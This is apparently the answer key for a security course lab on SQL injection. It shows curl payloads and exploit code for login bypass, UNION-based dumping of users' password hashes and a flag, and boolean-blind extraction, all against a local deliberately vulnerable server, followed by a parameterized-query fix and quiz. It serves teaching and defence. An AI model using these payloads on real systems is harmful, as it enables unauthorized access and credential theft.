# Solution — Lab 07.1 SQL injection: login bypass, UNION extraction, boolean-blind

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 45–75 min · **Where to run it:** any Linux/macOS shell with Python 3 (stdlib `sqlite3`) and `curl`.
> All commands are run from the lab directory unless stated otherwise:
> `modules/07-injection/labs/sqli-login-union`
>
> Tip: the payloads contain spaces, quotes, `%` and `--`. Use `curl --data-urlencode` (POST) and `curl -G --data-urlencode` (GET) so curl encodes them for you and your shell doesn't eat the quotes.

---

## 1. The bug in one paragraph

Both routes build SQL with f-strings. `vulnerable/server.py` line 64–65 (login) splices `username` straight into `WHERE username = '{username}' AND ...`, and line 82 (search) splices `q` into `... LIKE '%{q}%'`. User input becomes part of the SQL *program*, not just its data, so a `'` ends the string literal early and everything after it is parsed as SQL. That yields three classic results: logging in as admin with `admin'--`, dumping every table with `UNION SELECT`, and reading data one bit at a time through a boolean oracle. Verbose `SQL error: ...` messages (lines 70, 87) hand the attacker the DBMS and the injection point for free.

## 2. Background you need

Read [Module 07 README, §2 SQL injection](../../README.md#2-sql-injection), especially §2.4 "How parameterization works internally".

The one idea: a SQL query is **compiled** into a bytecode program before it runs. If user input is part of the *string that gets compiled*, the input can add new syntax (quotes, `UNION`, comments). If instead the query is a fixed string with `?` placeholders, it's compiled once with no data present, and values are bound into slots afterwards — they can never be parsed as code.

```
  VULNERABLE                                   PATCHED
  "...WHERE username = '" + user + "'"         "...WHERE username = ?"   , (user,)
             │                                            │
             ▼  compile the whole thing                   ▼  compile the CONSTANT
   ┌───────────────────────────┐              ┌───────────────────────────┐
   │ user = admin'--            │              │ program has a PARAM slot   │
   │ → extra SQL tokens appear  │              │ for arg 1                  │
   │   in the compiled program  │              └───────────┬───────────────┘
   └───────────────────────────┘                          ▼ bind "admin'--" as TEXT
        injection                                 the ' and -- are just bytes
```

## 3. Step-by-step walkthrough

### Step 1 — Start the server and probe the injection point

```bash
# dir: modules/07-injection/labs/sqli-login-union
python3 vulnerable/server.py 19071 &
echo $!
curl -s "localhost:19071/search?q=mug"
```
```
Red mug | 9.5
Blue mug | 9.5
```
Now add a single quote:
```bash
curl -s "localhost:19071/search?q=mug'"
```
```
SQL error: unrecognized token: "'"
```
**What it means:** the quote broke the SQL syntax, and the server told us. One quote producing a SQL error is the classic SQLi fingerprint (LAB.md Step 1). The message also reveals the DBMS dialect (SQLite's wording).

### Step 2 — Login bypass

The login query is:
```sql
SELECT id, username, role FROM users WHERE username = '{username}' AND password_hash = '{h(password)}'
```
Set `username = admin'--`. After splicing:
```sql
SELECT id, username, role FROM users WHERE username = 'admin'--' AND password_hash = '...'
```
`--` starts a SQL comment, so the password check is gone.
```bash
curl -s -X POST localhost:19071/login --data-urlencode "username=admin'--" -d "password=x"
```
```
Welcome admin (admin)
```
Or log in as "whoever the first row is" with `' OR 1=1--`:
```bash
curl -s -X POST localhost:19071/login --data-urlencode "username=' OR 1=1--" -d "password=x"
```
```
Welcome admin (admin)
```
**Under the hood:** `WHERE username = '' OR 1=1` is true for every row; `fetchone()` returns the first, which is admin (id 1).

### Step 3 — Count the columns with `ORDER BY`

A `UNION` needs both halves to have the **same number of columns**. Find it by asking SQLite to sort by column N; it errors when N exceeds the real count. Prefix the value with `zzz%'` so it matches no product and only your injected rows come back.
```bash
for n in 1 2 3; do
  printf "n=$n: "
  curl -s -G "localhost:19071/search" --data-urlencode "q=zzz%' ORDER BY $n--" | head -c120; echo
done
```
```
n=1: 
n=2: 
n=3: SQL error: 1st ORDER BY term out of range - should be between 1 and 2
```
**What it means:** `ORDER BY 1` and `2` are fine (empty result, no error). `ORDER BY 3` errors, so the query returns **2 columns**.

### Step 4 — UNION-based extraction

Read the schema from SQLite's built-in catalog `sqlite_master`:
```bash
curl -s -G "localhost:19071/search" --data-urlencode "q=zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--"
```
```
products | CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, price REAL)
users | CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT UNIQUE, password_hash TEXT,
                            role TEXT, secret_note TEXT)
```
Now that you know the `users` columns, dump them. There are only 2 output columns, so use `||` (SQLite string concatenation) to pack several fields into each:
```bash
curl -s -G "localhost:19071/search" --data-urlencode "q=zzz%' UNION SELECT username || ':' || role, password_hash || ' ' || secret_note FROM users--"
```
```
admin:admin | 5c2364ffa6877de6074ebfcef1c6562c7e9a9eeedd6e5b1e62a1a3d76f5f2aeb FLAG{union_select_all_the_things}
alice:user | cefd4bcd86ca3d6d9d1064593870b4cd4fdb3fef0136b1c43684cb7f58a29036 alice likes cats
```
There's the flag and both password hashes. The `zzz%'` prefix matched nothing, so the result table contains *only* the attacker's `UNION` rows.

```
   products rows (0, because zzz% matches nothing)
 ┌──────────────┬────────────┐
 │  (none)      │            │       UNION SELECT (2 cols, appended)
 ├──────────────┴────────────┤      ┌──────────────────────────────┐
 │  attacker's SELECT output │  ◄── │ username||':'||role , hash||… │
 └───────────────────────────┘      └──────────────────────────────┘
```

### Step 5 — Boolean-blind extraction (one bit per request)

Even with no error messages and no UNION output, a page that behaves differently for true vs false conditions is an oracle. `Teapot` is a real product:
```bash
curl -s -G "localhost:19071/search" --data-urlencode "q=Teapot%' AND (1=1)--"; echo "|"
curl -s -G "localhost:19071/search" --data-urlencode "q=Teapot%' AND (1=2)--"; echo "|end"
```
```
Teapot | 24.0|
|end
```
`AND (1=1)` → Teapot shows (TRUE). `AND (1=2)` → nothing (FALSE). One bit per request. Recover the first character of admin's hash by binary search on its ASCII code:
```bash
curl -s -G "localhost:19071/search" --data-urlencode \
 "q=Teapot%' AND ((SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > 52)--"
```
If "Teapot" appears, the code is > 52; narrow the range. ~7 requests pin down one character (the exploit automates this).

### Step 6 — Run the full exploit, then stop the server

```bash
python3 exploit/exploit.py 19071; echo "exit code: $?"
```
```
[login bypass] admin'-- -> 200 'Welcome admin (admin)'
[union] column count via ORDER BY: 2
[union] schema dump -> 200
    products | CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, price REAL)
    users | CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT UNIQUE, password_hash TEXT,
                                role TEXT, secret_note TEXT)
[union] users dump -> 200
    admin:admin | 5c2364ffa6877de6074ebfcef1c6562c7e9a9eeedd6e5b1e62a1a3d76f5f2aeb FLAG{union_select_all_the_things}
    alice:user | cefd4bcd86ca3d6d9d1064593870b4cd4fdb3fef0136b1c43684cb7f58a29036 alice likes cats
[blind] first char of admin hash = '5' (binary search, ~7 requests)
{'login_bypass': True, 'union': True, 'blind': True}
EXPLOIT SUCCEEDED
exit code: 0
```
```bash
kill %1
```

### Step 7 — Everything fails against the patched server

```bash
python3 patched/server.py 19071 &
curl -s -X POST localhost:19071/login --data-urlencode "username=admin'--" -d "password=x"; echo
curl -s -G "localhost:19071/search" --data-urlencode "q=zzz%' UNION SELECT username, password_hash FROM users--"; echo "|end"
curl -s -G "localhost:19071/search" --data-urlencode "q=O'Brien's"; echo "|quotes-ok"
```
```
Invalid credentials
|end
|quotes-ok
```
The login bypass now returns 401. The UNION returns nothing (it's a literal product-name search for the string `zzz%' UNION SELECT...`, which matches no product). And `O'Brien's`, a legitimate value with a quote, is handled fine — returns 200 with an empty product list, not a 500. `kill %1` when done.

## 4. The exploit, explained

```python
def login_bypass():
    st, body = post("/login", {"username": "admin'--", "password": "whatever"})
    return st == 200 and "admin" in body
```
Comments out the password check, as in Step 2.

```python
for n in range(1, 6):
    st, _ = get("/search", {"q": f"zzz%' ORDER BY {n}--"})
    if st != 200:
        break
    cols = n
```
`ORDER BY n` until the server 500s; the last n that worked is the column count. (Note: against the *patched* server every request is 200, so this loop reports `5` — a false column count — because there's no SQL error to stop it. The UNION step then finds no flag, so the exploit still correctly reports failure.)

```python
get("/search", {"q": "zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--"})
get("/search", {"q": "zzz%' UNION SELECT username || ':' || role, password_hash || ' ' || secret_note FROM users--"})
return st == 200 and "FLAG{" in body
```
Schema dump, then data dump packed into 2 columns with `||`. Success = the flag came back.

```python
def oracle(cond):
    st, body = get("/search", {"q": f"Teapot%' AND ({cond})--"})
    return "Teapot" in body
...
while lo < hi:
    mid = (lo + hi) // 2
    if oracle(f"(SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > {mid}"):
        lo = mid + 1
    else:
        hi = mid
```
A textbook boolean-blind binary search: each request reveals whether the target byte is above `mid`, halving the range (~7 requests for a printable ASCII char).

The `--legit` mode checks a real login works, a real search works, and `O'Brien's` (a quote in legitimate data) returns 200 — so a fix that rejected quotes instead of handling them would fail.

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`):

```diff
 def h(pw):
+    # Lab simplification. Real systems: argon2id/scrypt/bcrypt with per-user salt (Module 05).
     return hashlib.sha256(pw.encode()).hexdigest()
+
+def like_escape(s):
+    return s.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")
 ...
 # ---- login ----
-        query = (f"SELECT id, username, role FROM users "
-                 f"WHERE username = '{username}' AND password_hash = '{h(password)}'")
-        row = con.execute(query).fetchone()
-        ...
-        if row:
+        row = con.execute(
+            "SELECT id, username, role, password_hash FROM users WHERE username = ?",
+            (username,),
+        ).fetchone()
+        ...
+        if row and hmac.compare_digest(row[3], h(password)):
             return self.send(200, f"Welcome {row[1]} ({row[2]})")
 # ---- search ----
-        query = f"SELECT name, price FROM products WHERE name LIKE '%{q}%'"
-        rows = con.execute(query).fetchall()
+        rows = con.execute(
+            "SELECT name, price FROM products WHERE name LIKE ? ESCAPE '\\'",
+            (f"%{like_escape(q)}%",),
+        ).fetchall()
```

| Change | Why it closes the hole |
|---|---|
| **`?` placeholders** on both queries | The SQL string is now a constant. `sqlite3` compiles it with `sqlite3_prepare_v2()` before any data exists, then binds values with `sqlite3_bind_text()`. The bound bytes are never tokenised, so `'`, `--`, `UNION` are just characters. This is the fix. |
| **Password check moved into Python** (`hmac.compare_digest`) | The query no longer contains auth logic, so there's nothing in SQL to comment out. Constant-time compare avoids a timing oracle on the hash. |
| **Generic error messages** | `500 internal error` instead of `SQL error: <detail>`. Removes the free DBMS/schema feedback that made blind work easy. (Not an injection fix on its own.) |
| **`LIKE ... ESCAPE '\'` + `like_escape`** | A user typing `%` or `_` now searches for the literal character instead of a wildcard. This is a correctness / DoS fix (stops `%` matching everything), not an injection fix. |

**What it still does NOT cover:**
- **Identifiers can't be bound.** Table/column names and `ORDER BY` direction are not data; you can't use `?` for them. If any of those is user-controlled, you need a strict **allowlist** (map `sort=price` → the literal string `"price"`).
- **Second-order injection.** Data stored safely and later concatenated into *another* query is still injectable. Every query needs placeholders, not just the one near the input.
- **Password storage.** `sha256` with no salt is a lab shortcut; real systems use argon2id/scrypt/bcrypt (Module 05).
- **WAF rules** that match `UNION SELECT` or `'--` are an attack *signal*, not a fix; they're easy to evade (`UN/**/ION`, case, encodings).

## 6. Verify

```bash
# dir: modules/07-injection/labs/sqli-login-union   (stop any server on 19071 first)
bash test.sh; echo "exit code: $?"
```
Real output (trimmed):
```
== exploit vs vulnerable ==
[login bypass] admin'-- -> 200 'Welcome admin (admin)'
[union] column count via ORDER BY: 2
...
    admin:admin | 5c2364...2aeb FLAG{union_select_all_the_things}
[blind] first char of admin hash = '5' (binary search, ~7 requests)
{'login_bypass': True, 'union': True, 'blind': True}
EXPLOIT SUCCEEDED
== exploit vs patched ==
[login bypass] admin'-- -> 401 'Invalid credentials'
[union] column count via ORDER BY: 5
[blind] no boolean oracle
{'login_bypass': False, 'union': False, 'blind': False}
EXPLOIT FAILED
== functional check vs patched ==
legit login=True search=True quotes=True
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your shell errors or mangles the payload | Unquoted `'`, spaces, `%`, `--` | Use `curl --data-urlencode` / `-G --data-urlencode`; let curl encode it |
| Login bypass returns 401 on the vulnerable server | `--data-urlencode` not used, so `'` got dropped | Quote and URL-encode the username exactly: `username=admin'--` |
| UNION returns a mix of products and your rows | Your prefix matches real products | Start the value with something that matches nothing: `zzz%'` |
| UNION errors "SELECTs ... do not have the same number of result columns" | Wrong column count | Recount with `ORDER BY n--`; this query needs exactly 2 |
| Blind oracle always "true" or always "false" | Base product (`Teapot`) chosen wrong, or `%` not closing the `LIKE` | Use a product that exists and the pattern `Teapot%' AND (...)--` |
| `ORDER BY` count comes back as 5 on the patched server | Patched search treats the whole value as a literal, so every request is 200 | Expected; it means injection is blocked |
| `Address already in use` | Old server still on 19071 | `kill %1` or `pkill -f "server.py 19071"` |

## 8. Check your understanding

1. Why does `admin'--` log you in without the password?
   <details><summary>Answer</summary>The spliced query becomes <code>...WHERE username = 'admin'--' AND password_hash = '...'</code>. <code>--</code> comments out the rest, so only the username is checked, and it matches admin.</details>

2. What is the purpose of the `zzz%'` prefix before a `UNION SELECT`?
   <details><summary>Answer</summary>It makes the original <code>LIKE</code> match zero products, so the result set contains only the rows the attacker's SELECT produces, uncluttered by real products.</details>

3. The patched code still builds the `LIKE` value with an f-string: `f"%{like_escape(q)}%"`. Why isn't that SQL injection?
   <details><summary>Answer</summary>That f-string builds the <em>parameter value</em>, which is passed as a bound argument (<code>(value,)</code>) to a constant query with <code>?</code>. The value is never concatenated into the SQL text, so it can't become code. <code>like_escape</code> only neutralises <code>%</code>/<code>_</code> wildcards.</details>

4. Why can't you use a `?` placeholder for an `ORDER BY` column chosen by the user?
   <details><summary>Answer</summary>Placeholders bind <em>values</em>, not <em>identifiers</em> or SQL keywords. A column name/sort direction is part of the query structure, compiled before binding. Use an allowlist that maps user input to known-safe column names.</details>

5. The vulnerable server returns `SQL error: ...` details. Removing them is good practice, but why is it not a fix for SQL injection?
   <details><summary>Answer</summary>The injection still works; you just lose easy feedback. Boolean-blind and time-based techniques extract data with no error messages at all. The real fix is parameterization, which stops input becoming code in the first place.</details>
